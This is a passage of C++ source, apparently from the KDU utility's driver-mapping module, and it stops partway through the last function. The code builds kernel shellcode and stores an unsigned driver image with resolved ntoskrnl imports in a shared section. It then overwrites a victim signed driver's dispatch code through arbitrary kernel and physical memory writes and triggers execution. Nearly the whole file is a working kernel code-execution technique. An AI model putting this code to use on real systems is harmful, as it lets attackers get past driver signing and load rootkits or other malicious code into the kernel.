/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2020 - 2026
*
*  TITLE:       DRVMAP.CPP
*
*  VERSION:     1.51
*
*  DATE:        16 Nov 2026
*
*  Driver mapping routines.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"

/*
* KDUShowPayloadResult
*
* Purpose:
*
* Query and display shellcode result.
*
*/
NTSTATUS KDUShowPayloadResult(
    _In_ PKDU_CONTEXT Context,
    _In_ HANDLE SectionHandle,
    _In_ BOOL EventSignaled
)
{
    NTSTATUS ntStatus;
    ULONG payloadSize = 0;
    NTSTATUS payloadStatus;
    SIZE_T viewSize;
    ULONG_PTR payloadInformation;

    union {
        union {
            PAYLOAD_HEADER_V1* v1;
            PAYLOAD_HEADER_V2* v2;
            PAYLOAD_HEADER_V3* v3;
        } Version;
        PVOID Ref;
    } pvPayloadHead;

    pvPayloadHead.Ref = NULL;

    ScSizeOf(Context->ShellVersion, &payloadSize);
    viewSize = ALIGN_UP_BY(payloadSize, PAGE_SIZE);

    ntStatus = NtMapViewOfSection(SectionHandle,
        NtCurrentProcess(),
        &pvPayloadHead.Ref,
        0,
        PAGE_SIZE,
        NULL,
        &viewSize,
        ViewUnmap,
        0,
        PAGE_READONLY);

    if (!NT_SUCCESS(ntStatus) || pvPayloadHead.Ref == NULL) {
        supPrintfEvent(kduEventError,
            "[!] Cannot map shellcode section, NTSTATUS (%lX)\r\n", ntStatus);
        return STATUS_UNSUCCESSFUL;
    }

    //
    // IoStatus and StageState are at version-independent offsets.
    //
    payloadStatus = pvPayloadHead.Version.v1->IoStatus.Status;
    payloadInformation = pvPayloadHead.Version.v1->IoStatus.Information;

    supPrintfEvent(kduEventInformation,
        "[~] Shellcode result: NTSTATUS (0x%lX), stage %lu\r\n",
        (ULONG)payloadStatus,
        (ULONG)pvPayloadHead.Version.v1->StageState);

    switch (Context->ShellVersion) {

    case KDU_SHELLCODE_V2:
        supPrintfEvent(kduEventInformation,
            "[~] V2: status reports work item queuing, not payload completion\r\n");
        supPrintfEvent(kduEventInformation,
            "[~] System worker: 0x%p\r\n", (PVOID)payloadInformation);
        break;

    case KDU_SHELLCODE_V3:
        supPrintfEvent(kduEventInformation,
            "[~] V3: final stage result (driver object creation or DriverEntry)\r\n");
        break;

    case KDU_SHELLCODE_V4:
    case KDU_SHELLCODE_V1:
    default:
        supPrintfEvent(kduEventInformation,
            "[~] V1/V4: status reports system thread creation, not DriverEntry result\r\n");
        break;
    }

    if (payloadStatus == STATUS_UNSUCCESSFUL) {
        if (EventSignaled) {
            supPrintfEvent(kduEventWarning,
                "[~] Pre-map initializer, but stager signalled: it ran and failed before storing a result (section map or pool allocation)\r\n");
        }
        else {
            supPrintfEvent(kduEventInformation,
                "[~] Pre-map initializer, no signal: stager never ran, or failed to reference the payload section\r\n");
        }
    }

    NtUnmapViewOfSection(NtCurrentProcess(), pvPayloadHead.Ref);

    return payloadStatus;
}

/*
* KDUpFindCodeCave
*
* Purpose:
*
* Find a run of padding bytes inside the victim .text section large enough for the
* shellcode and not crossing a page boundary.
*
* Keeps neighbouring functions intact.
*
*/
BOOL KDUpFindCodeCave(
    _In_ PVOID ImageBase,
    _In_ ULONG NeedSize,
    _Out_ PULONG CaveOffset)
{
    ULONG sectionSize = 0, pass;
    PBYTE section;

    *CaveOffset = 0;
    if (ImageBase == NULL || NeedSize == 0)
        return FALSE;

    section = (PBYTE)ntsupLookupImageSectionByName(
        (CHAR*)TEXT_SECTION,
        TEXT_SECTION_LENGTH,
        ImageBase,
        &sectionSize);

    if (!section || sectionSize < NeedSize)
        return FALSE;

    // Prefer 0xCC (int3 fill, 0x0 as fallback).
    for (pass = 0; pass < 2; ++pass) {

        BYTE filler = (pass == 0) ? 0xCC : 0x00;
        ULONG run = 0, runStart = 0;

        for (ULONG i = 0; i < sectionSize; ++i) {

            if (section[i] == filler) {

                if (run == 0) runStart = i;
                ++run;

                if (run >= NeedSize) {

                    ULONG rva = (ULONG)((PBYTE)(section + runStart) - (PBYTE)ImageBase);
                    if (((rva & 0xfff) + NeedSize) <= PAGE_SIZE) {
                        *CaveOffset = rva;
                        return TRUE;
                    }
                    run = 0;
                }
            }
            else {
                run = 0;
            }
        }
    }
    return FALSE;
}

/*
* KDUStorePayloadInSection
*
* Purpose:
*
* Load input file as image, resolve import and store result in shared section.
*
*/
BOOL KDUStorePayloadInSection(
    _In_ PKDU_CONTEXT Context,
    _Out_ PHANDLE SectionHandle,
    _Out_ PSIZE_T ViewSize,
    _In_ PVOID ImageBase,
    _In_ ULONG_PTR KernelImage,
    _In_ ULONG_PTR KernelBase
)
{
    BOOL bSuccess = FALSE;
    NTSTATUS ntStatus = STATUS_UNSUCCESSFUL;
    HANDLE sectionHandle = NULL;
    PVOID pvSharedSection = NULL, dataPtr = NULL;

    PIMAGE_NT_HEADERS ntHeader;

    SIZE_T allocHeadSize = 0;
    ULONG allocImageSize = 0;

    union {
        union {
            PAYLOAD_HEADER_V1* v1;
            PAYLOAD_HEADER_V2* v2;
            PAYLOAD_HEADER_V3* v3;
        } Version;
        PVOID Ref;
    } pvPayloadHead;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    *SectionHandle = NULL;
    *ViewSize = 0;

    do {

        SIZE_T cbPayloadHead;

        switch (Context->ShellVersion) {
        case KDU_SHELLCODE_V3:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V3);
            break;
        case KDU_SHELLCODE_V2:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V2);
            break;
        case KDU_SHELLCODE_V1:
        default:
            cbPayloadHead = sizeof(PAYLOAD_HEADER_V1);
            break;
        }

        allocHeadSize = cbPayloadHead;

        //
        // Allocate space for header per version.
        //
        pvPayloadHead.Ref = supHeapAlloc(cbPayloadHead);
        if (pvPayloadHead.Ref == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Error, payload header not allocated\r\n");

            break;
        }

        ntHeader = RtlImageNtHeader(ImageBase);
        if (ntHeader == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Input image has no valid NT headers, abort\r\n");

            break;
        }

        //
        // Resolve import (ntoskrnl only).
        //
        ULONG isz = ntHeader->OptionalHeader.SizeOfImage;
        allocImageSize = isz;

        dataPtr = supHeapAlloc(isz);
        if (dataPtr) {
            RtlCopyMemory(dataPtr, ImageBase, isz);

            printf_s("[+] Resolving kernel import for input driver\r\n");
            supResolveKernelImport((ULONG_PTR)dataPtr, KernelImage, KernelBase);

        }
        else {

            supPrintfEvent(kduEventError,
                "[!] Could not allocate memory for image\r\n");

            break;
        }

        //
        // Create an unnamed shared section. The handle is handed to the stager
        // through the shellcode structure, so a name would only make the
        // section enumerable and writable by any administrator.
        //
        LARGE_INTEGER liSectionSize;
        SIZE_T viewSize = ALIGN_UP_BY((SIZE_T)isz + cbPayloadHead, PAGE_SIZE);

        liSectionSize.QuadPart = viewSize;
        *ViewSize = viewSize;

        ntStatus = NtCreateSection(&sectionHandle,
            SECTION_ALL_ACCESS,
            NULL,
            &liSectionSize,
            PAGE_READWRITE,
            SEC_COMMIT,
            NULL);

        if (!NT_SUCCESS(ntStatus)) {
            supShowHardError("[!] Error, cannot create shared section", ntStatus);
            break;
        }

        ntStatus = NtMapViewOfSection(sectionHandle,
            NtCurrentProcess(),
            &pvSharedSection,
            0,
            PAGE_SIZE,
            NULL,
            &viewSize,
            ViewUnmap,
            MEM_TOP_DOWN,
            PAGE_READWRITE);

        if (NT_SUCCESS(ntStatus)) {

            printf_s("[+] Resolving payload import\r\n");

            if (ScResolveImportForPayload(
                Context->ShellVersion,
                pvPayloadHead.Ref,
                KernelImage,
                KernelBase))
            {
                EncodeBuffer(dataPtr, isz, Context->EncryptKey);

                switch (Context->ShellVersion) {
                case KDU_SHELLCODE_V3:
                    pvPayloadHead.Version.v3->ImageSize = isz;
                    break;
                case KDU_SHELLCODE_V2:
                    pvPayloadHead.Version.v2->ImageSize = isz;
                    break;
                case KDU_SHELLCODE_V1:
                default:
                    pvPayloadHead.Version.v1->ImageSize = isz;
                    break;
                }

                //
                // This field is version independent.
                //
                pvPayloadHead.Version.v1->IoStatus.Status = STATUS_UNSUCCESSFUL;

                //
                // Execution stage, version independent offset, too.
                //
                pvPayloadHead.Version.v1->StageState = KDU_STAGE_INIT;

                if (!ScStoreVersionSpecificData(Context, pvPayloadHead.Ref)) {

                    supPrintfEvent(kduEventError,
                        "[!] Error, cannot store additional data for shellcode\r\n");

                    break;
                }

                RtlCopyMemory(pvSharedSection, pvPayloadHead.Ref, cbPayloadHead);
                RtlCopyMemory(RtlOffsetToPointer(pvSharedSection, cbPayloadHead), dataPtr, isz);

                NtUnmapViewOfSection(NtCurrentProcess(), pvSharedSection);
                *SectionHandle = sectionHandle;
                bSuccess = TRUE;
            }
            else {

                supPrintfEvent(kduEventError,
                    "[!] Error, resolving additional import failed\r\n");

            }

        }
        else {
            supShowHardError("[!] Error, shared section not mapped", ntStatus);
        }

    } while (FALSE);

    SetLastError(RtlNtStatusToDosError(ntStatus));

    if (dataPtr) {
        RtlSecureZeroMemory(dataPtr, allocImageSize);
        supHeapFree(dataPtr);
    }
    if (pvPayloadHead.Ref) {
        RtlSecureZeroMemory(pvPayloadHead.Ref, allocHeadSize);
        supHeapFree(pvPayloadHead.Ref);
    }

    if (bSuccess == FALSE) {

        if (pvSharedSection) NtUnmapViewOfSection(NtCurrentProcess(), pvSharedSection);
        if (sectionHandle) NtClose(sectionHandle);

    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return bSuccess;
}

/*
* KDUSetupShellCode
*
* Purpose:
*
* Construct shellcode data, init code.
*
*/
PVOID KDUSetupShellCode(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase,
    _Out_ PHANDLE SectionHandle)
{
    NTSTATUS ntStatus;
    ULONG procSize = 0;
    SIZE_T viewSize = 0;
    HANDLE sectionHandle = NULL;
    UNICODE_STRING ustr;

    ULONG_PTR KernelBase, KernelImage = 0;

    PVOID pvShellCode = NULL;

    WCHAR szNtOs[MAX_PATH * 2];

    FUNCTION_ENTER_MSG(__FUNCTION__);

    *SectionHandle = NULL;

    do {

        KernelBase = Context->NtOsBase;
        if (KernelBase == 0) {

            supPrintfEvent(kduEventError,
                "[!] Cannot query ntoskrnl loaded base, abort\r\n");

            break;
        }

        printf_s("[+] Loaded ntoskrnl base 0x%llX\r\n", KernelBase);

        //
        // Preload ntoskrnl.exe
        //
        _strcpy(szNtOs, USER_SHARED_DATA->NtSystemRoot);
        _strcat(szNtOs, L"\\system32\\ntoskrnl.exe");

        RtlInitUnicodeString(&ustr, szNtOs);
        ntStatus = LdrLoadDll(NULL, NULL, &ustr, (PVOID*)&KernelImage);

        if ((!NT_SUCCESS(ntStatus)) || (KernelImage == 0)) {
            supShowHardError("[!] Error while loading ntoskrnl.exe", ntStatus);
            break;
        }

        printf_s("[+] Ntoskrnl.exe mapped at 0x%llX\r\n", KernelImage);
        Context->NtOsMappedBase = KernelImage;

        //
        // Prepare and store payload for later shellcode use.
        //
        if (!KDUStorePayloadInSection(Context,
            &sectionHandle,
            &viewSize,
            ImageBase,
            KernelImage,
            KernelBase))
        {

            supPrintfEvent(kduEventError,
                "[!] Error while mapping payload, abort\r\n");

            break;
        }

        *SectionHandle = sectionHandle;

        //
        // Allocate shellcode.
        //
        pvShellCode = ScAllocate(Context->ShellVersion,
            sectionHandle,
            viewSize,
            KernelImage,
            KernelBase,
            Context->MemoryTag,
            &procSize);

        if (pvShellCode == NULL)
            break;

        if (procSize == 0) {

            supPrintfEvent(kduEventError,
                "[!] Unexpected shellcode procedure size, abort\r\n");

            ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));
            pvShellCode = NULL;
            break;
        }

        printf_s("[+] Bootstrap code size = 0x%lX\r\n", procSize);

    } while (FALSE);

    //
    // The user mode ntoskrnl mapping is only required to resolve imports. Drop
    // it as soon as the shellcode is built so it does not stay in the module
    // list of this process.
    //
    if (KernelImage) {
        LdrUnloadDll((PVOID)KernelImage);
        Context->NtOsMappedBase = 0;
    }

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return pvShellCode;
}

/*
* KDUpAddPatchRecord
*
* Purpose:
*
* Archive the original bytes of a region that is about to be overwritten in
* physical memory, so it can be restored later.
*
*/
static BOOL KDUpAddPatchRecord(
    _In_ PKDU_PHYSMEM_ENUM_PARAMS Params,
    _In_ ULONG_PTR Address,
    _In_ const BYTE* Original,
    _In_ ULONG Length)
{
    PKDU_PATCH_RECORD record;

    if (Params->PatchRecords == NULL || Original == NULL)
        return FALSE;

    if (Length == 0 || Length > PAGE_SIZE)
        return FALSE;

    if (Params->ccPatchRecords >= KDU_PATCH_RECORD_MAX)
        return FALSE;

    record = &Params->PatchRecords[Params->ccPatchRecords];
    record->Address = Address;
    record->Length = Length;
    RtlCopyMemory(record->Original, Original, Length);

    Params->ccPatchRecords += 1;

    return TRUE;
}

/*
* KDUPagePatchCallback
*
* Purpose:
*
* Patch dispatch pages in physical memory.
*
* Every overwritten region is archived first and verified by a read back. Any
* failure stops the enumeration; the caller then restores the archived bytes.
*
*/
BOOL WINAPI KDUPagePatchCallback(
    _In_ ULONG_PTR Address,
    _In_ PVOID UserContext)
{
    BOOL bIoResult, bWriteResult;
    PKDU_PHYSMEM_ENUM_PARAMS Params = (PKDU_PHYSMEM_ENUM_PARAMS)UserContext;

    provReadPhysicalMemory ReadPhysicalMemory = Params->ReadPhysicalMemory;
    provWritePhysicalMemory WritePhysicalMemory = Params->WritePhysicalMemory;

    ULONG_PTR targetAddress = 0;

    PVOID dispatchSignature = Params->DispatchSignature;
    ULONG signatureSize = Params->DispatchSignatureLength;
    ULONG dispatchPageOffset = Params->DispatchHandlerPageOffset;

    BYTE buffer[PAGE_SIZE];
    BYTE check[5];

    //
    // A previous match already failed: stop scanning further ranges.
    //
    if (Params->bPatchFailed)
        return TRUE;

    //
    // Signature must fit inside the page buffer.
    //
    if ((SIZE_T)dispatchPageOffset + signatureSize > PAGE_SIZE)
        return FALSE;

    RtlSecureZeroMemory(&buffer, sizeof(buffer));

    if (!ReadPhysicalMemory(Params->DeviceHandle,
        Address,
        &buffer,
        PAGE_SIZE))
    {
        return FALSE;
    }

    if (signatureSize != RtlCompareMemory(dispatchSignature,
        RtlOffsetToPointer(buffer, dispatchPageOffset),
        signatureSize))
    {
        return FALSE;
    }

    printf_s("\t-> Found page with code at address 0x%llX\r\n", Address);
    Params->ccPagesFound += 1;

    //
    // Too many matches means the signature is not specific enough. Stop and
    // let the caller roll back what was already written instead of damaging
    // unrelated pages.
    //
    if (Params->ccPagesFound > KDU_PATCH_MAX_PAGES) {

        supPrintfEvent(kduEventError,
            "[!] Signature matched more than %lu pages, aborting\r\n",
            (ULONG)KDU_PATCH_MAX_PAGES);

        Params->bPatchFailed = TRUE;
        return TRUE;
    }

    bWriteResult = FALSE;

    if ((SIZE_T)dispatchPageOffset + (SIZE_T)Params->cbPayload > PAGE_SIZE) {

        unsigned char jmpcode[] = { 0xe9, 0x0, 0x0, 0x0, 0x0 };

        //
        // A 5-byte jump that itself crosses a page boundary cannot be written
        // reliably, skip this page.
        //
        if ((SIZE_T)dispatchPageOffset + sizeof(jmpcode) > PAGE_SIZE) {

            supPrintfEvent(kduEventWarning,
                "[~] Dispatch at 0x%llX is too close to the page end, skipping\r\n",
                Address + dispatchPageOffset);

            return FALSE;
        }

        *(PULONG)&jmpcode[1] = Params->JmpAddress;

        printf_s("\t--> Setting jump[%lX][%lX] at address 0x%llX\r\n",
            jmpcode[0],
            *(PULONG)&jmpcode[1],
            Address + dispatchPageOffset);

        //
        // Archive the exact regions before writing: the jump and the payload
        // area at the page head (the dispatch itself is in the upper half).
        //
        if (!KDUpAddPatchRecord(Params,
            Address + dispatchPageOffset,
            RtlOffsetToPointer(buffer, dispatchPageOffset),
            sizeof(jmpcode)) ||
            !KDUpAddPatchRecord(Params,
                Address,
                buffer,
                Params->cbPayload))
        {
            supPrintfEvent(kduEventError,
                "[!] Cannot archive physical page 0x%llX, aborting\r\n", Address);

            Params->bPatchFailed = TRUE;
            return TRUE;
        }

        targetAddress = Address + dispatchPageOffset;

        bIoResult = WritePhysicalMemory(Params->DeviceHandle,
            targetAddress,
            jmpcode,
            sizeof(jmpcode));

        if (bIoResult) {

            bIoResult = ReadPhysicalMemory(Params->DeviceHandle,
                targetAddress,
                check,
                sizeof(check)) &&
                (RtlCompareMemory(check, jmpcode, sizeof(check)) == sizeof(check));

            if (bIoResult) {

                printf_s("\t--> Memory has been modified at address 0x%llX\r\n", targetAddress);
                printf_s("\t--> Overwriting page at address 0x%llX\r\n", Address);

                targetAddress = Address;

                bIoResult = WritePhysicalMemory(Params->DeviceHandle,
                    targetAddress,
                    Params->pvPayload,
                    Params->cbPayload);

                if (bIoResult) {

                    PVOID verifyBuffer = supHeapAlloc(Params->cbPayload);
                    if (verifyBuffer) {

                        bIoResult = ReadPhysicalMemory(Params->DeviceHandle,
                            targetAddress,
                            verifyBuffer,
                            Params->cbPayload) &&
                            (RtlCompareMemory(verifyBuffer,
                                Params->pvPayload,
                                Params->cbPayload) == Params->cbPayload);

                        supHeapFree(verifyBuffer);
                    }
                    else {
                        bIoResult = FALSE;
                    }
                }
            }
        }

        bWriteResult = bIoResult;

    }
    else {

        targetAddress = Address + dispatchPageOffset;

        if (!KDUpAddPatchRecord(Params,
            targetAddress,
            RtlOffsetToPointer(buffer, dispatchPageOffset),
            Params->cbPayload))
        {
            supPrintfEvent(kduEventError,
                "[!] Cannot archive physical page 0x%llX, aborting\r\n", Address);

            Params->bPatchFailed = TRUE;
            return TRUE;
        }

        bIoResult = WritePhysicalMemory(Params->DeviceHandle,
            targetAddress,
            Params->pvPayload,
            Params->cbPayload);

        if (bIoResult) {

            PVOID verifyBuffer = supHeapAlloc(Params->cbPayload);
            if (verifyBuffer) {

                bIoResult = ReadPhysicalMemory(Params->DeviceHandle,
                    targetAddress,
                    verifyBuffer,
                    Params->cbPayload) &&
                    (RtlCompareMemory(verifyBuffer,
                        Params->pvPayload,
                        Params->cbPayload) == Params->cbPayload);

                supHeapFree(verifyBuffer);
            }
            else {
                bIoResult = FALSE;
            }
        }

        bWriteResult = bIoResult;
    }

    if (bWriteResult) {

        Params->ccPagesModified += 1;
        printf_s("\t--> Memory has been modified at address 0x%llX\r\n", targetAddress);

    }
    else {

        supPrintfEvent(kduEventError,
            "Could not modify memory at address 0x%llX\r\n", targetAddress);

        //
        // Stop immediately, the caller will restore archived bytes.
        //
        Params->bPatchFailed = TRUE;
        return TRUE;
    }

    return FALSE;
}

/*
* KDURollbackPhysPatches
*
* Purpose:
*
* Restore, in reverse order, every region archived by KDUPagePatchCallback.
*
*/
VOID KDURollbackPhysPatches(
    _In_ PKDU_PHYSMEM_ENUM_PARAMS Params)
{
    SIZE_T i;
    BOOL restored = TRUE;

    if (Params->PatchRecords == NULL)
        return;

    for (i = Params->ccPatchRecords; i > 0; --i) {

        PKDU_PATCH_RECORD record = &Params->PatchRecords[i - 1];

        if (!Params->WritePhysicalMemory(Params->DeviceHandle,
            record->Address,
            record->Original,
            record->Length))
        {
            restored = FALSE;
        }
    }

    if (Params->ccPatchRecords > 0) {

        printf_s(restored ? "[+] Victim physical pages restored\r\n"
            : "[!] Could not restore victim physical pages\r\n");
    }

    Params->ccPatchRecords = 0;
}

/*
* KDUpPhysPatchesAlloc
*
* Purpose:
*
* Allocate the archive used to roll physical memory writes back.
*
*/
BOOL KDUpPhysPatchesAlloc(
    _In_ PKDU_PHYSMEM_ENUM_PARAMS Params)
{
    Params->PatchRecords = (PKDU_PATCH_RECORD)supHeapAlloc(
        sizeof(KDU_PATCH_RECORD) * KDU_PATCH_RECORD_MAX);

    Params->ccPatchRecords = 0;
    Params->bPatchFailed = FALSE;

    return (Params->PatchRecords != NULL);
}

/*
* KDUpPhysPatchesFree
*
* Purpose:
*
* Release the archive.
*
*/
VOID KDUpPhysPatchesFree(
    _In_ PKDU_PHYSMEM_ENUM_PARAMS Params)
{
    if (Params->PatchRecords) {
        RtlSecureZeroMemory(Params->PatchRecords,
            sizeof(KDU_PATCH_RECORD) * KDU_PATCH_RECORD_MAX);
        supHeapFree(Params->PatchRecords);
        Params->PatchRecords = NULL;
    }

    Params->ccPatchRecords = 0;
}

/*
* KDUReadPayloadStageState
*
* Purpose:
*
* Read the stager execution stage from the payload section.
*
*/
BOOL KDUReadPayloadStageState(
    _In_ HANDLE SectionHandle,
    _Out_ PULONG StageState)
{
    NTSTATUS ntStatus;
    SIZE_T viewSize = PAGE_SIZE;
    PVOID view = NULL;

    if (StageState == NULL)
        return FALSE;

    *StageState = KDU_STAGE_INIT;

    ntStatus = NtMapViewOfSection(SectionHandle,
        NtCurrentProcess(),
        &view,
        0,
        PAGE_SIZE,
        NULL,
        &viewSize,
        ViewUnmap,
        0,
        PAGE_READONLY);

    if (!NT_SUCCESS(ntStatus) || view == NULL)
        return FALSE;

    *StageState = ((PPAYLOAD_HEADER_V1)view)->StageState;

    NtUnmapViewOfSection(NtCurrentProcess(), view);

    return TRUE;
}

/*
* KDUDriverMapInit
*
* Purpose:
*
* Allocate shellcode structure and create sync event.
*
*/
BOOL KDUDriverMapInit(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ImageBase,
    _Out_ PVOID* ShellCode,
    _Out_ PHANDLE SectionHandle,
    _Out_ PHANDLE SyncEventHandle
)
{
    PVOID pvShellCode;
    HANDLE sectionHandle = NULL, readyEventHandle;

    *ShellCode = NULL;
    *SectionHandle = NULL;
    *SyncEventHandle = NULL;

    pvShellCode = KDUSetupShellCode(Context, ImageBase, &sectionHandle);
    if (pvShellCode == NULL) {

        supPrintfEvent(kduEventError,
            "[!] Error while building shellcode, abort\r\n");

        if (sectionHandle) {
            NtClose(sectionHandle);
            sectionHandle = NULL;
        }

        return FALSE;
    }

    readyEventHandle = ScCreateReadyEvent(Context->ShellVersion, pvShellCode);
    if (readyEventHandle == NULL) {

        supPrintfEvent(kduEventError,
            "[!] Error building the ready event handle, abort\r\n");

        ScFree(pvShellCode, ScSizeOf(Context->ShellVersion, NULL));

        if (sectionHandle) {
            NtClose(sectionHandle);
            sectionHandle = NULL;
        }

        return FALSE;
    }

    *ShellCode = pvShellCode;
    *SectionHandle = sectionHandle;
    *SyncEventHandle = readyEventHandle;

    return TRUE;
}

/*
* KDUpMapDriverPhysicalTranslate
*
* Purpose:
*
* Process shellcode write through physical memory address translation.
*
*/
BOOL KDUpMapDriverPhysicalTranslate(
    _In_ PKDU_CONTEXT Context,
    _In_ PVOID ScBuffer,
    _In_ ULONG ScSize,
    _In_ HANDLE ScSectionHandle,
    _In_ HANDLE ReadyEventHandle,
    _In_ PVICTIM_IMAGE_INFORMATION VictimImageInformation,
    _In_ ULONG_PTR TargetAddress
)
{
    BOOL bSuccess = FALSE;
    HANDLE deviceHandle = Context->DeviceHandle;
    HANDLE victimDeviceHandle = NULL;
    KDU_PROVIDER* prov = Context->Provider;
    KDU_VICTIM_PROVIDER* victimProv = Context->Victim;

    provReadKernelVM ReadKernelVM = prov->Callbacks.ReadKernelVM;
    provWriteKernelVM WriteKernelVM = prov->Callbacks.WriteKernelVM;

    ULONG_PTR stagerAddress = TargetAddress;
    BOOL entryIsJmp = FALSE;
    BOOL wroteStager = FALSE, wroteEntry = FALSE;
    BOOL bKeepPatch = FALSE;
    ULONG stageState = KDU_STAGE_INIT;

    //
    // If the shellcode would cross a page at the dispatch, park it at the head of that
    // page and leave a 5-byte jmp at the dispatch. Otherwise write it at the dispatch.
    //
    if ((SIZE_T)VictimImageInformation->DispatchPageOffset + ScSize > PAGE_SIZE) {
        stagerAddress = TargetAddress - VictimImageInformation->DispatchPageOffset;
        entryIsJmp = TRUE;
    }

    //
    // rel32 derived from real addresses (independent of the JumpValue field).
    //
    BYTE jmpcode[5] = { 0xE9, 0, 0, 0, 0 };
    *(LONG*)&jmpcode[1] = (LONG)(stagerAddress - TargetAddress - 5);

    //
    // The 5-byte jump must fit inside the dispatch page.
    //
    if (entryIsJmp &&
        ((SIZE_T)VictimImageInformation->DispatchPageOffset + sizeof(jmpcode)) > PAGE_SIZE)
    {
        supPrintfEvent(kduEventError,
            "[!] Dispatch too close to the page end, abort\r\n");

        return FALSE;
    }

    //
    // Archive exactly the regions that will be written.
    //
    BYTE  originalEntryJmp[5] = { 0 };
    PVOID originalStager = NULL, originalEntry = NULL;
    BOOL  haveEntryJmp = FALSE, haveStager = FALSE, haveEntry = FALSE;

    if (entryIsJmp) {

        haveEntryJmp = ReadKernelVM(deviceHandle,
            TargetAddress,
            originalEntryJmp,
            sizeof(originalEntryJmp)) != FALSE;

        originalStager = supHeapAlloc(ScSize);
        if (originalStager) {
            haveStager = ReadKernelVM(deviceHandle,
                stagerAddress,
                originalStager,
                ScSize) != FALSE;
        }
    }
    else {
        originalEntry = supHeapAlloc(ScSize);
        if (originalEntry) {
            haveEntry = ReadKernelVM(deviceHandle,
                TargetAddress,
                originalEntry,
                ScSize) != FALSE;
        }
    }

    //
    // No rollback possible if we couldn't archive - refuse to patch.
    //
    if (entryIsJmp ? (!haveEntryJmp || !haveStager) : !haveEntry) {
        supPrintfEvent(kduEventError, "[!] Cannot archive original victim bytes, refusing to patch\r\n");
        if (originalStager)
            supHeapFree(originalStager);
        if (originalEntry)
            supHeapFree(originalEntry);
        return FALSE;
    }

    do {

        if (entryIsJmp) {
            printf_s("[~] Shellcode overlaps page boundary, stager goes to 0x%llX\r\n", stagerAddress);
            if (!WriteKernelVM(deviceHandle, TargetAddress, jmpcode, sizeof(jmpcode))) {
                supPrintfEvent(kduEventError, "[!] Error writing kernel memory, abort\r\n");
                break;
            }

            wroteEntry = TRUE;
        }

        //
        // Write shellcode.
        //
        printf_s("[+] Writing shellcode at 0x%llX address with size 0x%lX\r\n", stagerAddress, ScSize);
        if (!WriteKernelVM(deviceHandle, stagerAddress, ScBuffer, ScSize)) {
            supPrintfEvent(kduEventError, "[!] Error writing kernel memory, abort\r\n");
            break;
        }

        wroteStager = TRUE;

        //
        // Verify shellcode write.
        //
        PVOID verifyBuffer = supHeapAlloc(ScSize);
        if (verifyBuffer == NULL) {
            supPrintfEvent(kduEventError, "[!] Cannot allocate verify buffer, abort\r\n");
            break;
        }

        BOOL verified = ReadKernelVM(deviceHandle,
            stagerAddress,
            verifyBuffer,
            ScSize) && RtlCompareMemory(verifyBuffer, ScBuffer, ScSize) == ScSize;

        supHeapFree(verifyBuffer);

        if (!verified) {
            supPrintfEvent(kduEventError,
                "[!] Shellcode readback mismatch at 0x%llX, refusing to execute\r\n", stagerAddress);
            break;
        }

        //
        // Verify the entry jmp too (if set).
        //
        if (entryIsJmp) {
            BYTE check[5];
            if (!ReadKernelVM(deviceHandle, TargetAddress, check, sizeof(check)) ||
                RtlCompareMemory(check, jmpcode, sizeof(check)) != sizeof(check))
            {
                supPrintfEvent(kduEventError, "[!] Entry jmp readback mismatch, refusing to execute\r\n");
                break;
            }
        }

        printf_s("[+] Executing shellcode\r\n");
        VpExecutePayload(victimProv, &victimDeviceHandle);

        if (victimDeviceHandle == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Victim device open failed, stager never invoked\r\n");

        }
        else {

            if (WaitForSingleObject(ReadyEventHandle, KDU_SHELLCODE_TIMEOUT_MS) != WAIT_OBJECT_0) {

                supPrintfEvent(kduEventError,
                    "[!] Shellcode did not trigger the event within %lu ms.\r\n",
                    (ULONG)KDU_SHELLCODE_TIMEOUT_MS);

                //
                // Restoring the code the stager is executing would corrupt the
                // instruction stream. Only restore when it provably finished.
                //
                if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                    stageState == KDU_STAGE_DONE)
                {
                    supPrintfEvent(kduEventWarning,
                        "[~] Stager finished without signalling, restoring victim bytes\r\n");
                }
                else {
                    bKeepPatch = TRUE;
                    supPrintfEvent(kduEventWarning,
                        "[~] Stager may be executing, leaving the patch in place\r\n");
                }

            }
            else {
                bSuccess = TRUE;
            }
        }

        {
            NTSTATUS payloadStatus;

            payloadStatus = KDUShowPayloadResult(Context, ScSectionHandle, bSuccess);

            if (bSuccess && payloadStatus == STATUS_INVALID_PARAMETER)
                bSuccess = FALSE;
        }


    } while (FALSE);

    //
    // Restore only what was written.
    //
    if (wroteStager || wroteEntry) {

        BOOL bRestore = FALSE;

        if (bSuccess) {

            //
            // The stager reported completion, remove the traces after a short
            // delay so it can run past its own tail first.
            //
            if (KDUReadPayloadStageState(ScSectionHandle, &stageState) &&
                stageState == KDU_STAGE_DONE)
            {
                Sleep(250);
                bRestore = TRUE;
            }

        }
        else if (!bKeepPatch) {
            bRestore = TRUE;
        }

        if (bRestore) {

            BOOL restored = TRUE;

            if (wroteEntry && haveEntryJmp) {
                restored &= WriteKernelVM(deviceHandle,
                    TargetAddress,
                    originalEntryJmp,
                    sizeof(originalEntryJmp));
            }
            if (entryIsJmp && wroteStager && haveStager) {
                restored &= WriteKernelVM(deviceHandle,
                    stagerAddress,
                    originalStager,
                    ScSize);
            }
            if (!entryIsJmp && wroteStager && haveEntry) {
                restored &= WriteKernelVM(deviceHandle,
                    TargetAddress,
                    originalEntry,
                    ScSize);
            }

            printf_s(restored ? "[+] Victim bytes restored\r\n"
                : "[!] Could not restore victim bytes, expect instability\r\n");
        }
        else {
            printf_s("[!] Victim bytes intentionally left patched\r\n");
        }
    }

    //
    // Cleanup.
    //
    if (originalStager)
        supHeapFree(originalStager);
